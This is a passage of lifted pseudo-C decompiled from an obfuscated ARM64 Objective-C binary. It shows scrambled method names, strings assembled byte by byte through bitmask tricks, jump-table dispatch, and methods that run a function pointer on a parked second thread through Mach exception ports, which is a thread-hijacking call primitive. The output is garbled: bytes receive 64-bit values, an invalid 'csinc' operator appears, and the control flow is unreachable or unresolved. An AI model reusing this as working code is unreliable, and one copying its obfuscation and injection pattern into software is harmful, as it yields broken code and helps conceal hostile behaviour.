    *(uint8_t *)(0x101f9fe60 + 0x1c) = 0x3d;  /* 0x1013be894 */
    *(uint8_t *)(0x101f9fe60 + 0x1d) = 0x30;  /* 0x1013be8a4 */
    *(uint8_t *)(0x101f9fe60 + 0x1e) = 0xffffffffffffffff;  /* 0x1013be8b8 */
    *(uint8_t *)(0x101f9fe60 + 0x1f) = 0x25;  /* 0x1013be8c8 */
    *(uint8_t *)(0x101f9fe60 + 0x20) = 0x6e;  /* 0x1013be8e0 */
    *(uint8_t *)(0x101f9fe60 + 0x21) = 0xa;  /* 0x1013be8f8 */
    *(uint8_t *)(0x101f9fe60 + 0x22) = 0x78;  /* 0x1013be904 */
    *(uint8_t *)(0x101f9fe60 + 0x23) = 0xdf & (0xf2 | ~ 0xd2);  /* 0x1013be924 */
    *(uint8_t *)(0x101f9fe60 + 0x24) = 0x6c;  /* 0x1013be93c */
    *(uint8_t *)(0x101f9fe60 + 0x25) = 0x7b;  /* 0x1013be954 */
    *(uint8_t *)(0x101f9fe60 + 0x26) = 0x42 | (0x90 & ~ 0x52);  /* 0x1013be970 */
    *(uint8_t *)(0x101f9fe60 + 0x27) = 0x30;  /* 0x1013be980 */
    /* 0x1013be98c: bfxil w5, w6, #0, #3 */
    *(uint8_t *)(0x101f9fe60 + 0x28) = 0x7f;  /* 0x1013be990 */
    *(uint8_t *)(0x101f9fe60 + 0x29) = 0x25;  /* 0x1013be9a0 */
    *(uint8_t *)(0x101f9fe60 + 0x2a) = 0x6c;  /* 0x1013be9ac */
    *(uint8_t *)(0x101f9fe60 + 0x2b) = (0x16 & ~ 0xac) | 0xa8 ^ 0xd6;  /* 0x1013be9cc */
    *(uint8_t *)(0x101f9fe60 + 0x2c) = (0x10 & ~ 0x8d) | 0x8d ^ 0xe5;  /* 0x1013be9ec */
    *(uint8_t *)(0x101f9fe60 + 0x2d) = 0x0;  /* 0x1013bea04 */
    *(uint8_t *)(0x101f9fdf0) = 0x4c;  /* 0x1013bea1c */
    *(uint8_t *)(0x101f9fdf0 + 0x1) = 0x69;  /* 0x1013bea2c */
    *(uint8_t *)(0x101f9fdf0 + 0x2) = 0x76;  /* 0x1013bea3c */
    *(uint8_t *)(0x101f9fdf0 + 0x3) = 0x65;  /* 0x1013bea4c */
    *(uint8_t *)(0x101f9fdf0 + 0x4) = 0x43;  /* 0x1013bea5c */
    *(uint8_t *)(0x101f9fdf0 + 0x5) = 0x6f;  /* 0x1013bea6c */
    *(uint8_t *)(0x101f9fdf0 + 0x6) = (0x51 | ~ 0xc0) & 0xee;  /* 0x1013bea88 */
    *(uint8_t *)(0x101f9fdf0 + 0x7) = 0xdddddd74;  /* 0x1013bea94 */
    *(uint8_t *)(0x101f9fdf0 + 0x8) = 0x61;  /* 0x1013beaa0 */
    *(uint8_t *)(0x101f9fdf0 + 0x9) = 0x6f;  /* 0x1013beab8 */
    *(uint8_t *)(0x101f9fdf0 + 0xa) = (0x86 | ~ 0x17) & 0x7f;  /* 0x1013bead0 */
    *(uint8_t *)(0x101f9fdf0 + 0xb) = 0x65;  /* 0x1013beae0 */
    *(uint8_t *)(0x101f9fdf0 + 0xc) = 0x7b;  /* 0x1013beaf8 */
    *(uint8_t *)(0x101f9fdf0 + 0xd) = (0x6c | ~ 0xb3) & 0xb3;  /* 0x1013beb14 */
    *(uint8_t *)(0x101f9fdf0 + 0xe) = 0x52;  /* 0x1013beb24 */
    *(uint8_t *)(0x101f9fdf0 + 0xf) = 0x65;  /* 0x1013beb30 */
    *(uint8_t *)(0x101f9fdf0 + 0x10) = 0x6d;  /* 0x1013beb40 */
    *(uint8_t *)(0x101f9fdf0 + 0x11) = (0x5a & ~ 0x6f) | 0x25 ^ 0x5a;  /* 0x1013beb60 */
    *(uint8_t *)(0x101f9fdf0 + 0x12) = (0x84 & ~ 0xf0) | 0x70;  /* 0x1013beb78 */
    *(uint8_t *)(0x101f9fdf0 + 0x13) = (0x60 & ~ 0x5) | 0x5;  /* 0x1013beb90 */
    *(uint8_t *)(0x101f9fdf0 + 0x14) = (0x14 & ~ 0xa6) | 0xa2 ^ 0xfffffff1;  /* 0x1013beba8 */
    *(uint8_t *)(0x101f9fdf0 + 0x15) = 0x61;  /* 0x1013bebb4 */
    *(uint8_t *)(0x101f9fdf0 + 0x16) = 0x6c;  /* 0x1013bebc4 */
    *(uint8_t *)(0x101f9fdf0 + 0x17) = 0x6c;  /* 0x1013bebd4 */
    *(uint8_t *)(0x101f9fdf0 + 0x18) = 0x20;  /* 0x1013bebe4 */
    *(uint8_t *)(0x101f9fdf0 + 0x19) = (0x90 & ~ 0x41) | 0x41 ^ 0xffffff81;  /* 0x1013bebfc */
    *(uint8_t *)(0x101f9fdf0 + 0x1a) = 0x41;  /* 0x1013bec0c */
    *(uint8_t *)(0x101f9fdf0 + 0x1b) = 0x6b;  /* 0x1013bec20 */
    *(uint8_t *)(0x101f9fdf0 + 0x1c) = 0x7b;  /* 0x1013bec38 */
    *(uint8_t *)(0x101f9fdf0 + 0x1d) = 0xd9;  /* 0x1013bec54 */
    *(uint8_t *)(0x101f9fdf0 + 0x1e) = (0x94 | ~ 0x2) & 0x6b;  /* 0x1013bec70 */
    *(uint8_t *)(0x101f9fdf0 + 0x1f) = 0x67;  /* 0x1013bec80 */
    *(uint8_t *)(0x101f9fdf0 + 0x20) = 0x9d;  /* 0x1013bec9c */
    *(uint8_t *)(0x101f9fdf0 + 0x21) = 0xffffff69;  /* 0x1013beca8 */
    *(uint8_t *)(0x101f9fdf0 + 0x22) = 0x6e;  /* 0x1013becbc */
    *(uint8_t *)(0x101f9fdf0 + 0x23) = 0xffffffffffffffff;  /* 0x1013becd0 */
    *(uint8_t *)(0x101f9fdf0 + 0x24) = (0xe8 & ~ 0xc8) | 0x0;  /* 0x1013becec */
    *(uint8_t *)(0x101f9fdf0 + 0x25) = 0x72;  /* 0x1013becfc */
    *(uint8_t *)(0x101f9fdf0 + 0x26) = 0x12;  /* 0x1013bed18 */
    *(uint8_t *)(0x101f9fdf0 + 0x27) = 0x8 | (0xa3 & ~ 0x28);  /* 0x1013bed38 */
    *(uint8_t *)(0x101f9fdf0 + 0x28) = 0x75;  /* 0x1013bed50 */
    *(uint8_t *)(0x101f9fdf0 + 0x29) = 0x9f & (0x64 | ~ 0x16);  /* 0x1013bed6c */
    *(uint8_t *)(0x101f9fdf0 + 0x2a) = (0x65 & ~ 0xb) | 0xa;  /* 0x1013bed88 */
    *(uint8_t *)(0x101f9fdf0 + 0x2b) = 0x65;  /* 0x1013bed98 */
    *(uint8_t *)(0x101f9fdf0 + 0x2c) = 0x97;  /* 0x1013bedb0 */
    *(uint8_t *)(0x101f9fdf0 + 0x2d) = 0x20;  /* 0x1013bedbc */
    *(uint8_t *)(0x101f9fdf0 + 0x2e) = 0x72;  /* 0x1013bedc8 */
    *(uint8_t *)(0x101f9fdf0 + 0x2f) = 0xffffffffffffffeb;  /* 0x1013beddc */
    *(uint8_t *)(0x101f9fdf0 + 0x30) = 0x77;  /* 0x1013bede8 */
    *(uint8_t *)(0x101f9fdf0 + 0x31) = 0xffffff20;  /* 0x1013bedf4 */
    *(uint8_t *)(0x101f9fdf0 + 0x32) = 0x70;  /* 0x1013bee00 */
    *(uint8_t *)(0x101f9fdf0 + 0x33) = (0x30 & ~ 0x3f) | 0xf ^ 0x60;  /* 0x1013bee1c */
    *(uint8_t *)(0x101f9fdf0 + 0x34) = 0x14 | (0xea & ~ 0x7c);  /* 0x1013bee34 */
    *(uint8_t *)(0x101f9fdf0 + 0x35) = 0x7e;  /* 0x1013bee4c */
    *(uint8_t *)(0x101f9fdf0 + 0x36) = 0x74;  /* 0x1013bee64 */
    *(uint8_t *)(0x101f9fdf0 + 0x37) = 0xff & (0xa | ~ 0x6f);  /* 0x1013bee84 */
    *(uint8_t *)(0x101f9fdf0 + 0x38) = 0x72;  /* 0x1013bee90 */
    *(uint8_t *)(0x101f9fdf0 + 0x39) = 0x73;  /* 0x1013beea4 */
    *(uint8_t *)(0x101f9fdf0 + 0x3a) = 0x3e;  /* 0x1013beeb0 */
    *(uint8_t *)(0x101f9fdf0 + 0x3b) = (0x20 & ~ 0x20) | 0x0;  /* 0x1013beec8 */
    *(uint64_t *)(0x102083efc) = 0x1;  /* 0x1013beed0 */
    *(uint64_t *)(frame + 0x178) = frame + 0x0;  /* 0x1013beed8 */
    *(uint64_t *)(frame + 0x184) = timeout;  /* 0x1013beee8 */
    *(uint64_t *)(frame + 0x174) = (timeout > 0x2710 ? timeout : 0x2710);  /* 0x1013beef0 */
    uint64_t t_eef8 = sub_1013bbf58(functionPointer, 0x26, 0xa6, 0x60 & ~ 0x5, 0x6f, 0xae);  /* 0x1013beef8 */
    *(uint64_t *)(frame + 0x188) = t_eef8;  /* 0x1013beefc */
    *(uint64_t *)(frame + 0x28c) = (x21 > 0x8 ? 1 : 0);  /* 0x1013bef08 */
    if ((x21 > 0x8 ) goto L_1013bf004;  /* 0x1013bef1c */
    goto L_1013bef20;  /* 0x1013bef1c */
    uint64_t t_ef34 = (uint64_t)_memcpy(x21 + 0x40, x26, x21 << 0x3);  /* 0x1013bef34 */
    _bzero((x21 + 0x40) + x21, x21 - 0x40);  /* 0x1013bef44 */
    [0x5a & ~ 0x6f mN4xK7pD9s:*(uint64_t *)((0x5a & ~ 0x6f) + 0xe68) withState:x21 + 0x40 pc:0xa5 lr:x24];  /* 0x1013bef6c */
    *(uint64_t *)(frame + 0x25c) = *(uint8_t *)((0x5a & ~ 0x6f) + 0x188);  /* 0x1013bef74 */
    goto *(dispatch_101fa49d0[*(uint8_t *)((0x5a & ~ 0x6f) + 0x188)]);  /* table 101fa49d0, 64 entries; first: 0x1013befa0, 0x1013bef88, 0x1013befa0, 0x1013bf088, 0x1013bf0a8, 0x1013bf0d0 ... */  /* 0x1013bef84 */
    uint64_t t_ef88 = sub_1013ff120(0, @selector(mN4xK7pD9s:withState:pc:lr:), *(uint64_t *)((0x5a & ~ 0x6f) + 0xe68), x21 + 0x40, 0xa5, x24);  /* 0x1013bef88 */
    *(uint64_t *)(frame + 0x24c) = t_ef88;  /* 0x1013bef8c */
    goto *(dispatch_101fa49e0[t_ef88]);  /* table 101fa49e0, 64 entries; first: 0x1013befa0, 0x1013bf088, 0x1013bf0a8, 0x1013bf0d0, 0x1013befa0, 0x1013bf0d0 ... */  /* 0x1013bef9c */
    uint64_t t_efa8 = sub_10100cb8c(x21, x21 + 0x40, *(uint64_t *)((0x5a & ~ 0x6f) + 0xe68), x21 + 0x40, 0xa5, x24);  /* 0x1013befa8 */
    *(uint64_t *)(frame + 0x20c) = (t_efa8 ^ 0x1) csinc 0 ^ 0x1;  /* 0x1013befc0 */
    goto *(dispatch_101fa4a10[(t_efa8 ^ 0x1) csinc 0 ^ 0x1]);  /* table 101fa4a10, 64 entries; first: 0x1013bf1ac, 0x1013befd4, 0x1013bf000, 0x1013bf0ec, 0x1013bf128, 0x1013bf1d0 ... */  /* 0x1013befd0 */
    uint64_t t_efe8 = sub_10100cb50(exceptionPort, x21 + 0x40, (timeout > 0x2710 ? timeout : 0x2710), 0x0, 0xa5, x24);  /* 0x1013befe8 */
    *(uint64_t *)(frame + 0x1fc) = t_efe8;  /* 0x1013befec */
    goto *(dispatch_101fa4a20[t_efe8]);  /* table 101fa4a20, 64 entries; first: 0x1013bf000, 0x1013bf0ec, 0x1013bf128, 0x1013bf1d0, 0x1013bf14c, 0x1013bf1d0 ... */  /* 0x1013beffc */
    goto L_1013bf1ac;  /* 0x1013bf000 */
L_1013bf004:;
    uint64_t t_f00c = sub_1013bbf58(*(uint64_t *)(vC3tH8qM2w + 0x138), x21 + 0x40, (timeout > 0x2710 ? timeout : 0x2710), 0x0, 0xa5, x24);  /* 0x1013bf00c */
L_1013bf02c:;
    id r_f03c = objc_msgSend(self, x21 + 0x40);  /* 0x1013bf03c */
    uint64_t t_f044 = (uint64_t)_objc_retainAutoreleasedReturnValue(r_f03c);  /* 0x1013bf044 */
    id r_f054 = objc_msgSend(t_f044, 0xa5);  /* 0x1013bf054 */
    _objc_release(t_f044);  /* 0x1013bf05c */
    *(uint64_t *)(frame + 0x26c) = (0x9 == x21 ? 1 : 0);  /* 0x1013bf06c */
    if ((0x9 == x21 ) goto L_1013bef20;  /* 0x1013bf080 */
    goto L_1013bf084;  /* 0x1013bf080 */
    goto L_1013bf02c;  /* 0x1013bf084 */
L_1013bf088:;
    /* ldr x8, [x21 + 0x140] (untracked base) */
    *(uint64_t *)(frame + 0x23c) = (x0 == 0xa5 ? 1 : 0);  /* 0x1013bf094 */
    if ((x0 == 0xa5 ) goto L_1013bf0d0;  /* 0x1013bf0a4 */
    goto L_1013bf0a8;  /* 0x1013bf0a4 */
    uint64_t t_f0b0 = sub_1013bbf58(t_f044, 0xa5, frame + 0x230, 0x0, 0xa5, x24);  /* 0x1013bf0b0 */
    *(uint64_t *)(frame + 0x22c) = (0x9 == t_f0b0 ? 1 : 0);  /* 0x1013bf0bc */
    goto *(*(uint64_t *)((*(uint64_t *)(frame + 0x230)) + (0x9 == t_f0b0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013bf0cc */
    [self setLastError:0x101f9fe90];  /* 0x1013bf0e4 */
    goto L_1013bf1ac;  /* 0x1013bf0e8 */
L_1013bf0ec:;
    uint64_t t_f0f0 = sub_1013bbf58(*(uint64_t *)((x21 + 0x40) + 0x140), @selector(setLastError:), 0x101f9fe90, 0x0, 0xa5, x24);  /* 0x1013bf0f0 */
    uint64_t t_f0fc = sub_1013bbf58(*(uint64_t *)((x21 + 0x40) + 0x130), @selector(setLastError:), 0x101f9fe90, 0x0, 0xa5, x24);  /* 0x1013bf0fc */
    uint64_t t_f108 = sub_1013bbf58(t_f044, @selector(setLastError:), 0x101f9fe90, 0x0, 0xa5, x24);  /* 0x1013bf108 */
    *(uint64_t *)(frame + 0x1ec) = (t_f0f0 == t_f108 ? 1 : 0);  /* 0x1013bf114 */
    if ((t_f0f0 == t_f108 ) goto L_1013bf1d0;  /* 0x1013bf124 */
    goto L_1013bf128;  /* 0x1013bf124 */
    uint64_t t_f12c = sub_1013bbf58(t_f044, @selector(setLastError:), 0x101f9fe90, 0x0, 0xa5, x24);  /* 0x1013bf12c */
    *(uint64_t *)(frame + 0x1dc) = (t_f0fc == t_f12c ? 1 : 0);  /* 0x1013bf138 */
    if ((t_f0fc == t_f12c ) goto L_1013bf1d0;  /* 0x1013bf148 */
    goto L_1013bf14c;  /* 0x1013bf148 */
    *(uint64_t *)(frame + 0x8) = *(uint64_t *)((x21 + 0x40) + 0x140);  /* 0x1013bf168 */
    *(uint64_t *)(frame + 0x10) = *(uint64_t *)((x21 + 0x40) + 0x130);  /* 0x1013bf168 */
    *(uint64_t *)(frame + 0x0) = *(uint64_t *)(frame + 0x148);  /* 0x1013bf170 */
    [0x4008000000000214 stringWithFormat:0x101f9feb0];  /* 0x1013bf17c */
    uint64_t t_f184 = (uint64_t)_objc_retainAutoreleasedReturnValue(0);  /* 0x1013bf184 */
    id r_f1a0 = [self setLastError:t_f184];  /* 0x1013bf1a0 */
    _objc_release(t_f184);  /* 0x1013bf1a8 */
L_1013bf1ac:;
L_1013bf1b0:;
    return 0x0;  /* 0x1013bf1cc */
    uint64_t t_f1dc = sub_10100cb8c(x21 + 0x40, (x21 + 0x40) + 0x40, t_f184, 0x0, 0xa5, x24);  /* 0x1013bf1dc */
    goto L_1013bf1b0;  /* 0x1013bf1e8 */
}

- (unsigned long long)uC8rV4kN2s:(int)uC8rV4kN2s functionName:(const char *)functionName functionPointer:(void *)functionPointer args:(unsigned long long)args argCount:(unsigned long long)argCount
{
    uint8_t frame[0x210];
    uint64_t r_f884;
L_1013bf1ec:;
    *(uint64_t *)(frame + 0x1f8) = 0x101fa4a50;  /* 0x1013bf230 */
    *(uint64_t *)(frame + 0x1f4) = ((*(uint32_t *)(0x102083f00)) == 0x0 ? 1 : 0);  /* 0x1013bf248 */
    *(uint64_t *)(frame + 0x1e8) = 0x101fa2ae0;  /* 0x1013bf25c */
    *(uint64_t *)(frame + 0x1e4) = 0x61;  /* 0x1013bf264 */
    *(uint64_t *)(frame + 0x1d8) = 0x101fa4a60;  /* 0x1013bf270 */
    *(uint64_t *)(frame + 0x1c8) = 0x101fa2ae0;  /* 0x1013bf274 */
    *(uint64_t *)(frame + 0x1c4) = 0x69;  /* 0x1013bf27c */
    *(uint64_t *)(frame + 0x1b8) = 0x101fa4a70;  /* 0x1013bf288 */
    *(uint64_t *)(frame + 0x1a8) = 0x101fa4a80;  /* 0x1013bf294 */
    *(uint64_t *)(frame + 0x198) = 0x101fa4a90;  /* 0x1013bf2a0 */
    *(uint64_t *)(frame + 0x188) = 0x101fa2ae0;  /* 0x1013bf2a4 */
    *(uint64_t *)(frame + 0x184) = 0x69;  /* 0x1013bf2a8 */
    *(uint64_t *)(frame + 0x178) = 0x101fa2ae0;  /* 0x1013bf2ac */
    *(uint64_t *)(frame + 0x174) = 0x69;  /* 0x1013bf2b0 */
    *(uint64_t *)(frame + 0x168) = 0x101fa2ae0;  /* 0x1013bf2b4 */
    *(uint64_t *)(frame + 0x164) = 0x69;  /* 0x1013bf2b8 */
    if (((*(uint32_t *)(0x102083f00)) == 0x0 ) goto L_1013bf338;  /* 0x1013bf2c0 */
    goto L_1013bf2c4;  /* 0x1013bf2c0 */
    *(uint64_t *)(0x102083f00) = 0x1;  /* 0x1013bf2c8 */
    *(uint64_t *)(frame + 0x1d4) = self->_creatingExtraThread;  /* 0x1013bf2d8 */
    goto *(dispatch_101fa4a60[self->_creatingExtraThread]);  /* table 101fa4a60, 64 entries; first: 0x1013bf2ec, 0x1013bf760, 0x1013bf778, 0x1013bf7b8, 0x1013bf870, 0x1013bf7d0 ... */  /* 0x1013bf2e8 */
    if (((x30 ^ x30 >> 62) & 1) == 0) goto L_1013bf334;  /* 0x1013bf32c */
L_1013bf330:;
    __builtin_trap();  /* brk ##0xc471 */  /* 0x1013bf330 */
L_1013bf334:;
    goto L_1018dae44;  /* 0x1013bf334 */
L_1013bf338:;
    *(uint8_t *)(0x101f9ff10) = 0xbd;  /* 0x1013bf35c */
    *(uint8_t *)(0x101f9ff10 + 0x1) = 0xdb & (0x26 | ~ 0x43);  /* 0x1013bf37c */
    *(uint8_t *)(0x101f9ff10 + 0x2) = (0x98 & ~ 0xfd) | 0x65 ^ 0x8;  /* 0x1013bf39c */
    *(uint8_t *)(0x101f9ff10 + 0x3) = 0x6f;  /* 0x1013bf3ac */
    *(uint8_t *)(0x101f9ff10 + 0x4) = (0x23 | ~ 0xa8) & 0xfc;  /* 0x1013bf3c8 */
    *(uint8_t *)(0x101f9ff10 + 0x5) = 0xaa;  /* 0x1013bf3e8 */
    *(uint8_t *)(0x101f9ff10 + 0x6) = (0x96 & ~ 0x1) | 0x1 ^ 0xd4;  /* 0x1013bf408 */
    *(uint8_t *)(0x101f9ff10 + 0x7) = 0x61;  /* 0x1013bf418 */
    *(uint8_t *)(0x101f9ff10 + 0x8) = 0x6c;  /* 0x1013bf42c */
    *(uint8_t *)(0x101f9ff10 + 0x9) = 0x6c;  /* 0x1013bf438 */
    *(uint8_t *)(0x101f9ff10 + 0xa) = 0x20;  /* 0x1013bf444 */
    *(uint8_t *)(0x101f9ff10 + 0xb) = (0x21 & ~ 0x1) | 0x0 ^ 0x53;  /* 0x1013bf468 */
    *(uint8_t *)(0x101f9ff10 + 0xc) = 0xffffff61;  /* 0x1013bf474 */
    *(uint8_t *)(0x101f9ff10 + 0xd) = 0x66;  /* 0x1013bf484 */
    *(uint8_t *)(0x101f9ff10 + 0xe) = 0x65;  /* 0x1013bf494 */
    *(uint8_t *)(0x101f9ff10 + 0xf) = 0x2d;  /* 0x1013bf4ac */
    *(uint8_t *)(0x101f9ff10 + 0x10) = 0xffffff69;  /* 0x1013bf4b8 */
    *(uint8_t *)(0x101f9ff10 + 0x11) = (0x9d & ~ 0xf9) | 0x60;  /* 0x1013bf4d4 */
    *(uint8_t *)(0x101f9ff10 + 0x12) = 0xffffffffffffffff;  /* 0x1013bf4e8 */
    *(uint8_t *)(0x101f9ff10 + 0x13) = (0x86 & ~ 0xe3) | 0x61;  /* 0x1013bf504 */
    *(uint8_t *)(0x101f9ff10 + 0x14) = 0xcccccc20;  /* 0x1013bf510 */
    *(uint8_t *)(0x101f9ff10 + 0x15) = 0x73;  /* 0x1013bf520 */
    *(uint8_t *)(0x101f9ff10 + 0x16) = 0x61;  /* 0x1013bf530 */
    *(uint8_t *)(0x101f9ff10 + 0x17) = 0x77;  /* 0x1013bf548 */
    *(uint8_t *)(0x101f9ff10 + 0x18) = (0x6f & ~ 0xa) | 0x0;  /* 0x1013bf564 */
    *(uint8_t *)(0x101f9ff10 + 0x19) = (0x67 | ~ 0xfc) & 0xfc;  /* 0x1013bf578 */
    *(uint8_t *)(0x101f9ff10 + 0x1a) = 0xef;  /* 0x1013bf590 */
    *(uint8_t *)(0x101f9ff10 + 0x1b) = 0x77;  /* 0x1013bf5a4 */
    *(uint8_t *)(0x101f9ff10 + 0x1c) = 0x78;  /* 0x1013bf5b4 */
    *(uint8_t *)(0x101f9ff10 + 0x1d) = 0x7f;  /* 0x1013bf5cc */
    *(uint8_t *)(0x101f9ff10 + 0x1e) = 0x9e;  /* 0x1013bf5e4 */
    *(uint8_t *)(0x101f9ff10 + 0x1f) = 0x70;  /* 0x1013bf5f4 */
    *(uint8_t *)(0x101f9ff10 + 0x20) = (0x12 & ~ 0x66) | 0x64;  /* 0x1013bf610 */
    *(uint8_t *)(0x101f9ff10 + 0x21) = 0x69;  /* 0x1013bf620 */
    *(uint8_t *)(0x101f9ff10 + 0x22) = 0x6f;  /* 0x1013bf630 */
    *(uint8_t *)(0x101f9ff10 + 0x23) = 0xf1;  /* 0x1013bf648 */
    *(uint8_t *)(0x101f9ff10 + 0x24) = 0x20;  /* 0x1013bf658 */
    *(uint8_t *)(0x101f9ff10 + 0x25) = (0x9d & ~ 0xe8) | 0x60;  /* 0x1013bf66c */
    *(uint8_t *)(0x101f9ff10 + 0x26) = 0x6e;  /* 0x1013bf67c */
    *(uint8_t *)(0x101f9ff10 + 0x27) = 0x61;  /* 0x1013bf68c */
    *(uint8_t *)(0x101f9ff10 + 0x28) = 0x76;  /* 0x1013bf698 */
    *(uint8_t *)(0x101f9ff10 + 0x29) = 0xffffff61;  /* 0x1013bf6a4 */
    *(uint8_t *)(0x101f9ff10 + 0x2a) = 0x69;  /* 0x1013bf6b4 */
    *(uint8_t *)(0x101f9ff10 + 0x2b) = 0x6c;  /* 0x1013bf6c4 */
    *(uint8_t *)(0x101f9ff10 + 0x2c) = 0x61;  /* 0x1013bf6d4 */
    *(uint8_t *)(0x101f9ff10 + 0x2d) = 0x62;  /* 0x1013bf6e0 */
    *(uint8_t *)(0x101f9ff10 + 0x2e) = 0xbb & (0x57 | ~ 0x3b);  /* 0x1013bf6fc */
    *(uint8_t *)(0x101f9ff10 + 0x2f) = 0x65;  /* 0x1013bf70c */
    *(uint8_t *)(0x101f9ff10 + 0x30) = 0x2f;  /* 0x1013bf724 */
    *(uint8_t *)(0x101f9ff10 + 0x31) = 0x0;  /* 0x1013bf734 */
    *(uint64_t *)(0x10193d000) = 0x1;  /* 0x1013bf73c */
    *(uint64_t *)(frame + 0x1d4) = self->_creatingExtraThread;  /* 0x1013bf74c */
    goto *(dispatch_101fa4a60[self->_creatingExtraThread]);  /* table 101fa4a60, 64 entries; first: 0x1013bf2ec, 0x1013bf760, 0x1013bf778, 0x1013bf7b8, 0x1013bf870, 0x1013bf7d0 ... */  /* 0x1013bf75c */
    *(uint64_t *)(frame + 0x1b4) = self->_safeIdleParked;  /* 0x1013bf764 */
    goto *(dispatch_101fa4a70[self->_safeIdleParked]);  /* table 101fa4a70, 64 entries; first: 0x1013bf778, 0x1013bf7b8, 0x1013bf870, 0x1013bf7d0, 0x1013bf7f0, 0x1013bf870 ... */  /* 0x1013bf774 */
    [self pL6rY9nF4k:uC8rV4kN2s exceptionPort:self->_secondExceptionPort lrMarker:((self->_secondThreadReturnTrap) == 0x0 ? 0x401 : self->_secondThreadReturnTrap) functionName:functionName functionPointer:functionPointer args:args argCount:0x10193d000];  /* 0x1013bf7ac */
L_1013bf7b0:;
    goto L_1013bf88c;  /* 0x1013bf7b4 */
L_1013bf7b8:;
    *(uint64_t *)(frame + 0x1a4) = self->_safeIdleHasException;  /* 0x1013bf7bc */
    goto *(dispatch_101fa4a80[self->_safeIdleHasException]);  /* table 101fa4a80, 64 entries; first: 0x1013bf870, 0x1013bf7d0, 0x1013bf7f0, 0x1013bf870, 0x1013c0a54, 0x1013bfb04 ... */  /* 0x1013bf7cc */
    *(uint64_t *)(frame + 0x194) = (x26 == 0x0 ? 1 : 0);  /* 0x1013bf7dc */
    if ((x26 == 0x0 ) goto L_1013bf870;  /* 0x1013bf7ec */
    goto L_1013bf7f0;  /* 0x1013bf7ec */
    _memcpy((frame + 0x200) - 0x160, x26, 0x160);  /* 0x1013bf7fc */
    /* 0x1013bf800: movi v0.2d, #0000000000000000 */
    /* [x26 + 0x0] = q0; (untracked base) */  /* 0x1013bf804 */
    /* [x26 + 0x8] = q0; (untracked base) */  /* 0x1013bf804 */
    /* [x26 + 0x20] = q0; (untracked base) */  /* 0x1013bf808 */
    /* [x26 + 0x28] = q0; (untracked base) */  /* 0x1013bf808 */
    /* [x26 + 0x40] = q0; (untracked base) */  /* 0x1013bf80c */
    /* [x26 + 0x48] = q0; (untracked base) */  /* 0x1013bf80c */
    /* [x26 + 0x60] = q0; (untracked base) */  /* 0x1013bf810 */
    /* [x26 + 0x68] = q0; (untracked base) */  /* 0x1013bf810 */
    /* [x26 + 0x80] = q0; (untracked base) */  /* 0x1013bf814 */
    /* [x26 + 0x88] = q0; (untracked base) */  /* 0x1013bf814 */
    /* [x26 + 0xa0] = q0; (untracked base) */  /* 0x1013bf818 */
    /* [x26 + 0xa8] = q0; (untracked base) */  /* 0x1013bf818 */
    /* [x26 + 0xc0] = q0; (untracked base) */  /* 0x1013bf81c */
    /* [x26 + 0xc8] = q0; (untracked base) */  /* 0x1013bf81c */
    /* [x26 + 0xe0] = q0; (untracked base) */  /* 0x1013bf820 */
    /* [x26 + 0xe8] = q0; (untracked base) */  /* 0x1013bf820 */
    /* [x26 + 0x100] = q0; (untracked base) */  /* 0x1013bf824 */
    /* [x26 + 0x108] = q0; (untracked base) */  /* 0x1013bf824 */
    /* [x26 + 0x120] = q0; (untracked base) */  /* 0x1013bf828 */
    /* [x26 + 0x128] = q0; (untracked base) */  /* 0x1013bf828 */
    /* [x26 + 0x140] = q0; (untracked base) */  /* 0x1013bf82c */
    /* [x26 + 0x148] = q0; (untracked base) */  /* 0x1013bf82c */
    self->_safeIdleParked = 0;  /* 0x1013bf830 */
    [self vC3tH8qM2w:(frame + 0x200) - 0x160 timeout:uC8rV4kN2s exceptionPort:self->_secondExceptionPort lrMarker:((self->_secondThreadReturnTrap) == 0x0 ? 0x401 : self->_secondThreadReturnTrap) functionName:functionName functionPointer:functionPointer args:0x10193d000 argCount:0x401];  /* 0x1013bf868 */
    goto L_1013bf7b0;  /* 0x1013bf86c */
L_1013bf870:;
    id r_f884 = [self setLastError:0x101f9ff50];  /* 0x1013bf884 */
L_1013bf88c:;
    return 0x0;  /* 0x1013bf8a4 */
}

- (unsigned long long)pL6rY9nF4k:(int)pL6rY9nF4k exceptionPort:(unsigned int)exceptionPort lrMarker:(unsigned long long)lrMarker functionName:(const char *)functionName functionPointer:(void *)functionPointer args:(unsigned long long)args argCount:(unsigned long long)argCount
{
    uint8_t frame[0x490];
    uint64_t r_1088;
    uint64_t r_1118;
    uint64_t r_1158;
    uint64_t r_11b8;
    uint64_t r_b58;
    uint64_t r_c40;
    uint64_t r_cbc;
    uint64_t r_cd8;
    uint64_t r_da8;
    uint64_t r_f9c;
    uint64_t t_100c;
    uint64_t t_106c;
    uint64_t t_10ac;
    uint64_t t_1124;
    uint64_t t_1164;
    uint64_t t_119c;
    uint64_t t_ac0;
    uint64_t t_ae4;
    uint64_t t_b3c;
    uint64_t t_c00;
    uint64_t t_c4c;
    uint64_t t_c84;
    uint64_t t_cc4;
    uint64_t t_d30;
    uint64_t t_d8c;
    uint64_t t_e0c;
    uint64_t t_e18;
    uint64_t t_e44;
    uint64_t t_e68;
    uint64_t t_eb0;
    uint64_t t_ebc;
    uint64_t t_ef4;
    uint64_t t_f24;
    uint64_t t_f50;
    uint64_t t_f80;
    uint64_t t_fd4;
    uint64_t t_ffc;
    uint64_t v1_c14;
    uint64_t v8_1014;
    uint64_t v8_dc0;
L_1013bf8a8:;
    *(uint64_t *)(frame + 0x1b0) = args;  /* 0x1013bf8d0 */
    *(uint64_t *)(frame + 0x198) = lrMarker;  /* 0x1013bf8d4 */
    *(uint64_t *)(frame + 0x1a0) = functionName;  /* 0x1013bf8d4 */
    *(uint64_t *)(frame + 0x470) = 0x101fa4aa0;  /* 0x1013bf8ec */
    *(uint64_t *)(frame + 0x46c) = ((*(uint32_t *)(0x102083f04)) == 0x0 ? 1 : 0);  /* 0x1013bf904 */
    *(uint64_t *)(frame + 0x460) = 0x101fa2ae0;  /* 0x1013bf918 */
    *(uint64_t *)(frame + 0x45c) = 0x6b;  /* 0x1013bf920 */
    *(uint64_t *)(frame + 0x450) = 0x101fa4ab0;  /* 0x1013bf934 */
    *(uint64_t *)(frame + 0x440) = 0x101fa4ac0;  /* 0x1013bf938 */
    *(uint64_t *)(frame + 0x430) = 0x101fa4ad0;  /* 0x1013bf94c */
    *(uint64_t *)(frame + 0x420) = 0x101fa4ae0;  /* 0x1013bf950 */
    *(uint64_t *)(frame + 0x410) = 0x101fa4af0;  /* 0x1013bf964 */
